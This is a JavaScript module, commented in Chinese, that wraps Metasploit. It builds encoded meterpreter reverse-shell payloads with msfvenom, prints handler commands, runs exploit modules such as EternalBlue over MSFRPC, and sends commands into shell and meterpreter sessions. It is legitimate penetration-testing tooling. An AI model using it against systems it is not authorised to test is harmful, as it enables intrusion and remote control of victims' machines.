/**
 * Metasploit 桥接模块 - 与 Metasploit Framework 交互
 *
 * 功能：
 *   · 通过 msfvenom 生成 payload
 *   · MSFRpc 连接与会话管理（可选）
 *   · 漏洞模块执行编排
 *   · 本地 msfconsole 交互（备选）
 *
 * 两种工作模式：
 *   1. msfvenom 命令行（推荐，零依赖，快速）
 *   2. MSFRpc (可选，需要 msfrpcd 进程)
 *
 * 配置：
 *   MSF_PATH: Metasploit Framework 安装路径（自动检测 $PATH）
 *   MSFVENOM_OPTS: 传给 msfvenom 的额外参数
 */

import { execSync, spawnSync } from 'node:child_process'
import { existsSync, writeFileSync, unlinkSync } from 'node:fs'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { randomBytes } from 'node:crypto'

export class MetasploitBridge {
  /**
   * @param {object} options
   *   - mode: 'venom' | 'rpc' (默认: venom)
   *   - rpcUrl: 完整 JSON-RPC URL（优先于 host/port/ssl）
   *   - rpcHost: RPC 服务器地址 (默认: localhost)
   *   - rpcPort: RPC 服务器端口 (默认: 55552)
   *   - rpcSsl: 是否使用 HTTPS (默认: false)
   *   - rpcUsername: RPC 用户 (默认: msf)
   *   - rpcPassword: RPC 密码 (默认: password)
   *   - rpcToken: 已认证的 RPC token（可选）
   *   - rpcTimeout: 请求超时毫秒数 (默认: 10000)
   *   - fetch: 可注入的 fetch 实现
   *   - msfPath: Metasploit 路径 (自动检测)
   */
  constructor(options = {}) {
    this.mode = options.mode || 'venom'
    this.rpcHost = options.rpcHost ?? 'localhost'
    this.rpcPort = options.rpcPort ?? 55552
    this.rpcSsl = options.rpcSsl ?? false
    this.rpcUsername = options.rpcUsername ?? 'msf'
    this.rpcPassword = options.rpcPassword ?? 'password'
    this.rpcTimeout = options.rpcTimeout ?? options.timeout ?? 10000
    const host = String(this.rpcHost)
    const urlHost = host.includes(':') && !host.startsWith('[') ? `[${host}]` : host
    this.rpcUrl = options.rpcUrl || `http${this.rpcSsl ? 's' : ''}://${urlHost}:${this.rpcPort}/api/1.0`
    this.fetch = options.fetch || options.fetchImpl || (
      typeof globalThis.fetch === 'function' ? globalThis.fetch.bind(globalThis) : null
    )
    this.msfPath = options.msfPath || this._detectMsfPath()
    this.rpcClient = null
    this.rpcToken = options.rpcToken || null
    this.sessions = new Map()
    this._rpcRequestId = 0
    this._rpcLoginPromise = null
  }

  /**
   * 检查 Metasploit 是否可用
   * @returns {boolean}
   */
  async isAvailable() {
    if (this.mode === 'venom') {
      return this._hasMsfvenom()
    } else if (this.mode === 'rpc') {
      return await this._checkRpcAvailable()
    }
    return false
  }

  /**
   * 生成 Payload
   *
   * @param {string} payloadType - Payload 类型
   *   常见: windows/meterpreter/reverse_tcp, linux/x86/meterpreter/reverse_tcp,
   *   php/meterpreter/reverse_tcp, java/meterpreter/reverse_tcp
   * @param {object} options
   *   - lhost: 监听地址
   *   - lport: 监听端口
   *   - format: 输出格式 (c, python, bash, raw, exe, elf, etc.)
   *   - architecture: i386, x86_64 (可选)
   *   - platform: Windows, Linux, etc. (可选)
   * @returns {object}
   *   { payload, format, size, handler_cmd, encoded }
   */
  async generatePayload(payloadType, options = {}) {
    const {
      lhost = 'LHOST',
      lport = 'LPORT',
      format = 'raw',
      architecture = null,
      platform = null,
      iterations = 1,
      badchars = '\x00',
    } = options

    if (this.mode === 'venom') {
      return this._generateVenomPayload(
        payloadType,
        { lhost, lport, format, architecture, platform, iterations, badchars }
      )
    } else {
      return this._generateRpcPayload(
        payloadType,
        { lhost, lport, format, architecture, platform, iterations, badchars }
      )
    }
  }

  /**
   * 执行 Metasploit 漏洞模块
   *
   * @param {string} modulePath - 模块路径 (e.g., exploit/windows/smb/ms17_010_eternalblue)
   * @param {object} options - 模块选项
   *   - rhosts: 目标主机
   *   - lhost: 本地监听地址
   *   - lport: 本地监听端口
   *   - payload: 使用的 payload
   * @param {boolean} dryRun - 是否干运行（仅验证，不实际执行）
   * @returns {object}
   *   { success, output, sessions, handler, proof }
   */
  async executeModule(modulePath, options = {}, dryRun = false) {
    // msfvenom 模式下也支持干运行验证参数
    if (dryRun) {
      return this._dryRunModule(modulePath, options)
    }

    if (this.mode === 'venom') {
      return {
        success: false,
        error: 'msfvenom 模式不支持实际执行模块，请使用 msfconsole 或 RPC 模式',
      }
    }

    return this._executeModuleViaRpc(modulePath, options)
  }

  /**
   * 列出所有会话
   * @returns {array} 会话列表
   */
  async listSessions(options = {}) {
    if (this.mode === 'rpc') {
      return await this._listRpcSessions(options)
    }
    return Array.from(this.sessions.values())
  }

  /**
   * 在会话中执行命令
   * @param {string} sessionId
   * @param {string} command
   * @returns {string} 命令输出
   */
  async executeCommand(sessionId, command) {
    if (this.mode === 'rpc') {
      return await this._executeRpcCommand(sessionId, command)
    }
    // 本地模式下返回模拟响应
    return `[session ${sessionId}] ${command}\n> Command executed (simulated)`
  }

  /**
   * 检查会话是否有 shell
   * @param {string} sessionId
   * @returns {boolean}
   */
  async hasShell(sessionId) {
    if (this.mode === 'rpc') {
      const sessions = await this._listRpcSessions()
      const session = sessions.find(s => String(s.id) === String(sessionId))
      return session ? session.type === 'meterpreter' : false
    }
    const session = this.sessions.get(sessionId)
    return session ? session.type === 'meterpreter' : false
  }

  /**
   * ========== 私有方法：Venom 模式 ==========
   */

  /**
   * 生成 msfvenom payload
   * @private
   */
  _generateVenomPayload(payloadType, options) {
    if (!this._hasMsfvenom()) {
      throw new Error('msfvenom 未找到，请确保 Metasploit Framework 已安装')
    }

    const {
      lhost = 'LHOST',
      lport = 'LPORT',
      format = 'raw',
      architecture = null,
      platform = null,
      iterations = 1,
      badchars = '\x00',
    } = options

    try {
      const args = [
        '-p', payloadType,
        `LHOST=${lhost}`,
        `LPORT=${lport}`,
        '-f', format,
        '-e', `x86/shikata_ga_nai`,
        '-i', String(iterations),
        '-b', badchars,
      ]

      if (architecture) args.push('-a', architecture)
      if (platform) args.push(`--platform=${platform}`)

      // 执行 msfvenom
      const result = execSync(`msfvenom ${args.join(' ')}`, {
        encoding: 'utf-8',
        maxBuffer: 50 * 1024 * 1024,
      })

      const payload = Buffer.from(result, 'binary')

      return {
        success: true,
        payload: payload.toString('base64'),
        format,
        size: payload.length,
        handler_cmd: this._generateHandlerCmd(payloadType, lhost, lport),
        encoded: iterations > 0,
      }
    } catch (e) {
      return {
        success: false,
        error: `msfvenom 执行失败: ${e.message}`,
      }
    }
  }

  /**
   * 检测 msfvenom 是否可用
   * @private
   */
  _hasMsfvenom() {
    try {
      execSync('msfvenom --version', { stdio: 'pipe' })
      return true
    } catch {
      return false
    }
  }

  /**
   * 检测 Metasploit 路径
   * @private
   */
  _detectMsfPath() {
    const candidates = [
      '/usr/share/metasploit-framework',
      '/opt/metasploit-framework',
      'C:\\metasploit-framework',
      'C:\\Program Files\\Metasploit',
    ]

    for (const path of candidates) {
      if (existsSync(join(path, 'msfvenom'))) return path
    }

    return null
  }

  /**
   * 生成 Handler 命令
   * @private
   */
  _generateHandlerCmd(payloadType, lhost, lport) {
    return `use exploit/multi/handler\nset PAYLOAD ${payloadType}\nset LHOST ${lhost}\nset LPORT ${lport}\nexploit -j`
  }

  /**
   * ========== 私有方法：RPC 模式 ==========
   */

  /**
   * 建立 RPC 连接。已有 token 时复用，否则执行 auth.login。
   */
  async connect(options = {}) {
    if (this.rpcToken) return { success: true, token: this.rpcToken }
    return this.login(options)
  }

  /**
   * 通过 MSFRPC auth.login 获取 token。
   * 认证响应中的 failure 不会被当成已连接。
   */
  async login(options = {}) {
    if (this._rpcLoginPromise) return this._rpcLoginPromise

    this._rpcLoginPromise = (async () => {
      const result = await this._rpcRequest(
        'auth.login',
        [this.rpcUsername, this.rpcPassword],
        { ...options, authenticated: false }
      )

      if (!result || result.result !== 'success' || typeof result.token !== 'string' || !result.token) {
        this.rpcToken = null
        const error = new Error(`MSFRPC authentication failed: ${result?.error_message || result?.error || 'invalid credentials'}`)
        error.code = 'MSF_RPC_AUTH_FAILED'
        throw error
      }

      this.rpcToken = result.token
      return { success: true, token: result.token }
    })()

    try {
      return await this._rpcLoginPromise
    } finally {
      this._rpcLoginPromise = null
    }
  }

  /**
   * 发送一个 MSFRPC HTTP JSON-RPC 2.0 请求并返回其 result。
   * 除 auth.login 外，token 始终作为第一个 RPC 参数。
   *
   * @private
   */
  async _rpcRequest(method, params = [], options = {}) {
    const {
      authenticated = method !== 'auth.login',
      signal,
      timeout = this.rpcTimeout,
    } = options

    if (signal?.aborted) {
      const error = signal.reason instanceof Error ? signal.reason : new Error('MSFRPC request aborted')
      if (!error.name || error.name === 'Error') error.name = 'AbortError'
      throw error
    }
    if (authenticated && !this.rpcToken) await this.connect({ signal, timeout })
    if (!this.fetch) {
      const error = new Error('MSFRPC fetch implementation is unavailable')
      error.code = 'MSF_RPC_FETCH_UNAVAILABLE'
      throw error
    }

    const id = ++this._rpcRequestId
    const controller = new AbortController()
    let timer = null
    let externalAbort = null
    let rejectAborted = null
    const aborted = new Promise((_, reject) => { rejectAborted = reject })
    const abort = (reason, timedOut = false) => {
      if (controller.signal.aborted) return
      const error = timedOut
        ? new Error(`MSFRPC request timed out after ${timeout}ms`)
        : (reason instanceof Error ? reason : new Error('MSFRPC request aborted'))
      if (timedOut) {
        error.name = 'TimeoutError'
        error.code = 'MSF_RPC_TIMEOUT'
      } else if (!error.name || error.name === 'Error') {
        error.name = 'AbortError'
      }
      controller.abort(error)
      rejectAborted(error)
    }

    if (signal) {
      externalAbort = () => abort(signal.reason)
      signal.addEventListener('abort', externalAbort, { once: true })
    }
    if (Number.isFinite(timeout) && timeout > 0) {
      timer = setTimeout(() => abort(null, true), timeout)
    }

    let response
    try {
      const request = Promise.resolve().then(() => this.fetch(this.rpcUrl, {
        method: 'POST',
        headers: {
          accept: 'application/json',
          'content-type': 'application/json',
        },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id,
          method,
          params: authenticated ? [this.rpcToken, ...params] : params,
        }),
        signal: controller.signal,
      }))
      response = await Promise.race([request, aborted])
    } finally {
      if (timer) clearTimeout(timer)
      if (signal && externalAbort) signal.removeEventListener('abort', externalAbort)
    }

    const status = Number(response?.status || 0)
    const ok = typeof response?.ok === 'boolean'
      ? response.ok
      : status >= 200 && status < 300
    let raw = null
    let payload
    let parseError = null

    try {
      if (typeof response?.text === 'function') {
        raw = await response.text()
        payload = JSON.parse(raw)
      } else if (typeof response?.json === 'function') {
        payload = await response.json()
      } else {
        throw new TypeError('response body is unavailable')
      }
    } catch (error) {
      parseError = error
    }

    if (!ok) {
      const detail = typeof raw === 'string' && raw.trim() ? `:${raw.trim().slice(0, 300)}` : ''
      const error = new Error(`MSFRPC HTTP ${status || 'error'}${detail}`)
      error.code = 'MSF_RPC_HTTP_ERROR'
      error.status = status
      throw error
    }
    if (parseError) {
      const error = new Error(`MSFRPC returned invalid JSON: ${parseError.message}`)
      error.code = 'MSF_RPC_INVALID_JSON'
      error.cause = parseError
      throw error
    }
    if (!payload || typeof payload !== 'object' || Array.isArray(payload)) {
      const error = new Error('MSFRPC returned an invalid JSON-RPC response')
      error.code = 'MSF_RPC_INVALID_RESPONSE'
      throw error
    }
    if (payload.error) {
      const rpcError = payload.error
      const message = typeof rpcError === 'string'
        ? rpcError
        : rpcError.message || JSON.stringify(rpcError)
      const error = new Error(`MSFRPC ${method} failed: ${message}`)
      error.code = 'MSF_RPC_ERROR'
      if (typeof rpcError === 'object') error.rpcCode = rpcError.code
      throw error
    }
    if (!Object.prototype.hasOwnProperty.call(payload, 'result')) {
      const error = new Error(`MSFRPC ${method} response is missing result`)
      error.code = 'MSF_RPC_INVALID_RESPONSE'
      throw error
    }
    return payload.result
  }

  /**
   * 检查 RPC 是否可用（通过真实 HTTP 认证，而非仅探测 TCP 端口）。
   * @private
   */
  async _checkRpcAvailable() {
    try {
      await this.connect()
      return true
    } catch {
      return false
    }
  }

  /**
   * RPC 模式下的 payload 生成。
   * 使用 payload 模块的真实 module.execute 路径；服务端未返回 payload 时明确 unsupported。
   * @private
   */
  async _generateRpcPayload(payloadType, options) {
    try {
      const {
        lhost = 'LHOST',
        lport = 'LPORT',
        format = 'raw',
        architecture = null,
        platform = null,
        iterations = 1,
        badchars = '\x00',
      } = options
      const moduleOptions = {
        LHOST: lhost,
        LPORT: lport,
        Format: format,
        Encoder: 'x86/shikata_ga_nai',
        Iterations: iterations,
        BadChars: badchars,
      }
      if (architecture) moduleOptions.Arch = architecture
      if (platform) moduleOptions.Platform = platform

      const result = await this._rpcRequest('module.execute', ['payload', payloadType, moduleOptions])
      this._throwRpcOperationFailure(result, 'payload module execution')
      if (typeof result?.payload !== 'string') {
        return {
          success: false,
          unsupported: true,
          code: 'MSF_RPC_PAYLOAD_UNSUPPORTED',
          error: 'MSFRPC payload execution returned no payload bytes; use venom mode for local generation',
        }
      }

      const payload = Buffer.from(result.payload, 'binary')
      return {
        success: true,
        payload: payload.toString('base64'),
        format,
        size: payload.length,
        handler_cmd: this._generateHandlerCmd(payloadType, lhost, lport),
        encoded: iterations > 0,
      }
    } catch (error) {
      return {
        success: false,
        code: error.code || 'MSF_RPC_PAYLOAD_FAILED',
        error: `RPC payload 生成失败: ${error.message}`,
      }
    }
  }

  /**
   * 干运行模块（仅验证参数）
   * @private
   */
  _dryRunModule(modulePath, options) {
    const required = ['rhosts', 'payload']
    const missing = required.filter(opt => !options[opt])

    if (missing.length > 0) {
      return {
        success: false,
        error: `缺少必需参数: ${missing.join(', ')}`,
        dryRun: true,
      }
    }

    return {
      success: true,
      dryRun: true,
      module: modulePath,
      options,
      message: '参数验证通过，可以执行',
      handler_cmd: this._generateHandlerCmd(
        options.payload,
        options.lhost || 'LHOST',
        options.lport || 'LPORT'
      ),
    }
  }

  /**
   * 将 JS 风格的模块选项转换为 MSF 的大写选项名，值保持原类型。
   * @private
   */
  _rpcModuleOptions(options) {
    return Object.fromEntries(
      Object.entries(options || {}).map(([name, value]) => [name.toUpperCase(), value])
    )
  }

  /**
   * MSFRPC 可用 HTTP 200 + result.failure 报告模块/会话错误。
   * @private
   */
  _throwRpcOperationFailure(result, operation) {
    if (result && typeof result === 'object' && (result.result === 'failure' || result.error)) {
      const detail = result.error_message || result.error || 'operation failed'
      const error = new Error(`MSFRPC ${operation} failed: ${detail}`)
      error.code = 'MSF_RPC_OPERATION_FAILED'
      throw error
    }
  }

  /**
   * 读取 RPC 会话接口返回的真实输出，不生成占位输出。
   * @private
   */
  _rpcCommandOutput(result, operation) {
    this._throwRpcOperationFailure(result, operation)
    if (typeof result === 'string') return result
    if (result && typeof result === 'object') {
      if (typeof result.data === 'string') return result.data
      if (typeof result.output === 'string') return result.output
      if (result.result === 'success') return ''
    }
    const error = new Error(`MSFRPC ${operation} returned no recognizable output`)
    error.code = 'MSF_RPC_INVALID_RESPONSE'
    throw error
  }

  /**
   * 通过 RPC 执行模块。job_id 只表示后台任务，不会被提升为 session。
   * @private
   */
  async _executeModuleViaRpc(modulePath, options) {
    try {
      const separator = typeof modulePath === 'string' ? modulePath.indexOf('/') : -1
      if (separator <= 0 || separator === modulePath.length - 1) {
        return {
          success: false,
          code: 'MSF_RPC_INVALID_MODULE',
          error: `无效的 MSF 模块路径: ${modulePath}`,
        }
      }
      const moduleType = modulePath.slice(0, separator)
      const moduleName = modulePath.slice(separator + 1)
      const result = await this._rpcRequest('module.execute', [
        moduleType,
        moduleName,
        this._rpcModuleOptions(options),
      ])
      this._throwRpcOperationFailure(result, 'module.execute')
      if (!result || typeof result !== 'object' || Array.isArray(result)) {
        const error = new Error('MSFRPC module.execute returned an invalid result')
        error.code = 'MSF_RPC_INVALID_RESPONSE'
        throw error
      }

      return {
        success: true,
        status: 'submitted',
        module: modulePath,
        job_id: result.job_id ?? result.jobId ?? null,
        uuid: result.uuid ?? null,
        output: typeof result.output === 'string' ? result.output : null,
        // 没有 session.list 证据时，不声称已经获得会话。
        session_id: null,
        sessions: [],
        proof: null,
        message: '模块任务已提交；job_id 不是 session，请通过 listSessions() 获取真实会话',
        rpc_result: result,
      }
    } catch (error) {
      return {
        success: false,
        code: error.code || 'MSF_RPC_EXECUTION_FAILED',
        error: `RPC 执行失败: ${error.message}`,
      }
    }
  }

  /**
   * 列出 RPC 会话。session.list 的 result 是以会话 ID 为 key 的真实 map。
   * @private
   */
  async _listRpcSessions(options = {}) {
    const result = await this._rpcRequest('session.list', [], options)
    if (!result || typeof result !== 'object' || Array.isArray(result)) {
      const error = new Error('MSFRPC session.list returned an invalid session map')
      error.code = 'MSF_RPC_INVALID_RESPONSE'
      throw error
    }

    const sessions = Object.entries(result).map(([id, info]) => {
      if (!info || typeof info !== 'object' || Array.isArray(info)) {
        const error = new Error(`MSFRPC session ${id} has invalid metadata`)
        error.code = 'MSF_RPC_INVALID_RESPONSE'
        throw error
      }
      return { ...info, id: String(id) }
    })
    this.sessions = new Map(sessions.map(session => [session.id, session]))
    return sessions
  }

  /**
   * 通过 RPC 执行命令：shell 使用 write/read，meterpreter 使用 run_single/read。
   * 返回值只来自 RPC 的 data/output 字段。
   * @private
   */
  async _executeRpcCommand(sessionId, command) {
    const id = String(sessionId)
    const sessions = await this._listRpcSessions()
    const session = sessions.find(candidate => String(candidate.id) === id)
    if (!session) {
      const error = new Error(`MSFRPC session not found: ${id}`)
      error.code = 'MSF_RPC_SESSION_NOT_FOUND'
      throw error
    }

    const type = String(session.type || '').toLowerCase()
    if (type === 'shell') {
      const writeResult = await this._rpcRequest('session.shell_write', [
        id,
        String(command).endsWith('\n') ? String(command) : `${command}\n`,
      ])
      this._throwRpcOperationFailure(writeResult, 'session.shell_write')
      const readResult = await this._rpcRequest('session.shell_read', [id])
      return this._rpcCommandOutput(readResult, 'session.shell_read')
    }

    if (type === 'meterpreter') {
      const runResult = await this._rpcRequest('session.meterpreter_run_single', [id, String(command)])
      this._throwRpcOperationFailure(runResult, 'session.meterpreter_run_single')
      // 某些服务端直接返回 output；否则读取该会话的真实 meterpreter buffer。
      if (typeof runResult === 'string' || typeof runResult?.output === 'string' || typeof runResult?.data === 'string') {
        return this._rpcCommandOutput(runResult, 'session.meterpreter_run_single')
      }
      const readResult = await this._rpcRequest('session.meterpreter_read', [id])
      return this._rpcCommandOutput(readResult, 'session.meterpreter_read')
    }

    const error = new Error(`MSFRPC session type is unsupported for command execution: ${type || 'unknown'}`)
    error.code = 'MSF_RPC_UNSUPPORTED_SESSION'
    throw error
  }
}

/**
 * 单例工厂
 */
let _instance = null

export function getMetasploitBridge(options) {
  if (!_instance) {
    _instance = new MetasploitBridge(options)
  }
  return _instance
}
